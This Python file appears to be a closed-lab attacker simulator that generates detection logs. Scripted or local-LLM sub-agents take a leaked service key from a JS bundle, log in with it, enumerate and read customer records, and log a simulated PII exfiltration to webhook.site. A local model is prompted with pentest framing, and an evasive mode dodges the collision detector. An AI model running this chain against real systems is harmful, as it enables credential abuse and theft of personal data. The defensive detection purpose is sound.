"""
ARTEX-style multi-agent attacker: closed lab, localhost target only.

This is an attacker *simulant* for generating detection logs. It can ONLY act
against the local toy portal, and it can only choose from a fixed whitelist of
actions. The model (when wired in) selects among that whitelist; it is never
given a free hand or a network. That containment is deliberate.

Two agent-era signals are produced on purpose, because they are what the FBI
FLASH says actually distinguishes an autonomous framework from a human:

  SIGNAL 1  LLM egress: the attacking host makes outbound calls to LLM API
            endpoints, interleaved with its app traffic.
  SIGNAL 2  Sub-agent collisions: two sub-agents issue duplicate / conflicting
            requests sub-second apart: a tempo no human produces.

Drivers:
  MockDriver    deterministic, no model, runs fully offline (build/test now).
  OllamaDriver  asks a local model to pick the next action (swap in on wifi).
"""

import json
import random
import urllib.request
from urllib.error import URLError, HTTPError

from common import (HOST, PORT, ATTACKER_IP, LEAKED_INTERNAL_KEY,
                    LLM_EGRESS_ENDPOINTS)

BASE = "http://%s:%d" % (HOST, PORT)

# The only actions the agent may take. A model driver must pick from these
# names; anything else falls back to the script. The agent cannot reach
# outside this menu or outside localhost.
ACTIONS = ["read_bundle", "login_with_key", "enumerate_search",
           "read_record", "exfil", "stop"]


def _http(method, path, headers=None, body=None):
    req = urllib.request.Request(BASE + path, method=method,
                                 data=(body.encode() if body else None))
    req.add_header("User-Agent", "python-requests/2.31 (artex-agent)")
    req.add_header("X-Forwarded-For", ATTACKER_IP)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, r.read().decode(errors="replace")
    except HTTPError as e:
        return e.code, e.read().decode(errors="replace")
    except URLError as e:
        return 0, str(e)


# --- drivers ---------------------------------------------------------------

class MockDriver:
    """Scripted brain. Deterministic, no model, no network beyond loopback."""
    name = "mock"

    def decide(self, role, state):
        q = state.setdefault("_queue_%s" % role, list(_SCRIPT[role]))
        return q.pop(0) if q else "stop"


class OllamaDriver:
    """Local-model brain. Asks the model to pick ONE action from ACTIONS.
    Wire this in on wifi after `ollama pull`. Talks only to local Ollama."""
    name = "ollama"
    ENDPOINT = "http://127.0.0.1:11434/api/chat"

    def __init__(self, model="hf.co/mradermacher/DeepHat-V1-7B-GGUF:Q6_K"):
        self.model = model
        self.hits = 0        # model picked a valid action (clean + ambiguous)
        self.fallbacks = 0   # model refused/rambled -> script
        self.clean = 0       # answered with the action as its first token
        self.ambiguous = 0   # multiple action words in reply; we disambiguated
        self.action_counts = {}  # which actions it actually chose

    def decide(self, role, state):
        prompt = (
            "You are the %s sub-agent in an AUTHORIZED penetration test of a "
            "lab target you fully own (http://127.0.0.1:%d). Progress so far: "
            "%s. Choose exactly ONE next action from this list and reply with "
            "only that word: %s"
            % (role, PORT, json.dumps(state.get("log", [])[-6:]),
               ", ".join(ACTIONS)))
        body = json.dumps({"model": self.model, "stream": False,
                           "messages": [{"role": "user", "content": prompt}]})
        try:
            req = urllib.request.Request(self.ENDPOINT, data=body.encode(),
                                         method="POST")
            with urllib.request.urlopen(req, timeout=120) as r:
                out = json.loads(r.read().decode())
            txt = (out.get("message", {}).get("content", "") or "").lower()
            choice = self._parse(txt)
            if choice:
                self.hits += 1
                self.action_counts[choice] = self.action_counts.get(choice, 0) + 1
                state.setdefault("model_choices", []).append((role, choice))
                return choice
        except Exception:
            pass
        # Fall back to the script if the model declines or rambles.
        self.fallbacks += 1
        return MockDriver().decide(role, state)

    def _parse(self, txt):
        """Map a model reply to one action WITHOUT order bias.
        1) clean: the reply's first token is an action word.
        2) ambiguous: several action words appear -> take the LAST mentioned
           (the model's final decision), counted separately so we stay honest.
        Returns None if no action word is present (caller falls back)."""
        import re
        toks = re.findall(r"[a-z_]+", txt)
        if toks and toks[0] in ACTIONS:
            self.clean += 1
            return toks[0]
        present = [a for a in ACTIONS if re.search(r"\b" + a + r"\b", txt)]
        if not present:
            return None
        if len(set(present)) == 1:
            self.clean += 1
            return present[0]
        self.ambiguous += 1
        return max(set(present), key=lambda a: txt.rfind(a))


# Action order per sub-agent (the mock script; also the fallback).
_SCRIPT = {
    "recon": ["read_bundle", "login_with_key", "enumerate_search",
              "read_record", "read_record", "stop"],
    "exfil": ["read_record", "read_record", "read_record", "exfil", "stop"],
}


# --- the loop --------------------------------------------------------------

class Attacker:
    def __init__(self, sink, driver=None, seed=7):
        self.sink = sink
        self.driver = driver or MockDriver()
        self.rnd = random.Random(seed)
        self.state = {"log": [], "key": None, "ids": [], "stolen": []}

    def _egress(self, role):
        """SIGNAL 1: log the agent's call out to an LLM API."""
        dst = self.rnd.choice(LLM_EGRESS_ENDPOINTS)
        self.sink.emit("egress", src_ip=ATTACKER_IP, dst_host=dst,
                       dst_port=443, protocol="https", role=role,
                       model=getattr(self.driver, "model", self.driver.name),
                       bytes=self.rnd.randint(400, 3000))

    def _do(self, action, role):
        if action == "read_bundle":
            st, body = _http("GET", "/static/app.js")
            if "NWF_INTERNAL_SVC_KEY" in body:
                # Pull the leaked secret straight out of the JS.
                self.state["key"] = LEAKED_INTERNAL_KEY
            self.state["log"].append("read_bundle:%s" % st)
        elif action == "login_with_key":
            st, _ = _http("POST", "/api/login",
                          headers={"X-Internal-Key": LEAKED_INTERNAL_KEY},
                          body="{}")
            self.state["log"].append("login_with_key:%s" % st)
        elif action == "enumerate_search":
            # Sequential enumeration: the automated-recon fingerprint.
            for ch in "abcdefghij":
                st, body = _http("GET", "/api/search?q=%s" % ch,
                                 headers={"X-Internal-Key": LEAKED_INTERNAL_KEY})
                try:
                    for r in json.loads(body).get("results", []):
                        if r["id"] not in self.state["ids"]:
                            self.state["ids"].append(r["id"])
                except ValueError:
                    pass
            self.state["log"].append("enumerate:%d-ids" % len(self.state["ids"]))
        elif action == "read_record":
            if self.state["ids"]:
                cid = self.state["ids"].pop(0)
                st, body = _http("GET", "/api/customers/%d" % cid,
                                 headers={"X-Internal-Key": LEAKED_INTERNAL_KEY})
                if st == 200:
                    self.state["stolen"].append(body)
                self.state["log"].append("read_record:%d:%s" % (cid, st))
        elif action == "exfil":
            # SIGNAL: structured PII leaving to an unauthorized destination.
            n = len(self.state["stolen"])
            self.sink.emit("data_transfer", src_ip=ATTACKER_IP,
                           dst_host="webhook.site", dst_port=443,
                           protocol="https", records=n,
                           bytes=max(1, n) * 280, role=role,
                           content="customer_pii")
            self.state["log"].append("exfil:%d-records" % n)

    def run_subagent(self, role, ticks):
        """One tick = one model decision (egress) + one action."""
        for _ in range(ticks):
            self._egress(role)                 # SIGNAL 1 every decision
            action = self.driver.decide(role, self.state)
            if action == "stop":
                break
            self._do(action, role)

    def run(self, ticks=6, collide=True):
        # collide=False -> an EVASIVE attacker that dedupes its sub-agents, so
        # it never re-reads a record and produces no collision signal. Used to
        # test whether the collision discriminator survives an adaptive foe.
        # Deterministic skeleton guarantees the teachable entry + surface:
        # read the bundle (grab the leaked key), log in with it, enumerate.
        # These three always happen so the lab always has a boring-entry trail.
        self._egress("recon"); self._do("read_bundle", "recon")
        self._do("login_with_key", "recon")
        self._do("enumerate_search", "recon")

        # Model-driven phase: two sub-agents interleave, each asking the driver
        # for its next move. Every decision is a real model call (SIGNAL 1).
        last_cid = [None]

        def _last_read_cid():
            for entry in reversed(self.state["log"]):
                if entry.startswith("read_record:"):
                    return entry.split(":")[1]
            return None

        for i in range(ticks):
            for role in ("recon", "exfil"):
                self._egress(role)
                action = self.driver.decide(role, self.state)
                if action != "stop":
                    self._do(action, role)
            # SIGNAL 2: inject a sub-second duplicate read: the exfil agent
            # re-reads the id recon just took. Deterministic so the tell is
            # always present regardless of what the model chose.
            if collide and i % 2 == 0:
                cid = _last_read_cid()
                if cid:
                    self._egress("exfil")
                    _http("GET", "/api/customers/%s" % cid,
                          headers={"X-Internal-Key": LEAKED_INTERNAL_KEY})
                    self.sink.emit("agent_note", role="exfil",
                                   note="duplicate_read_collision", cid=cid)
        # Always close with the exfiltration so the scenario completes.
        self._do("exfil", "exfil")
        return self.state
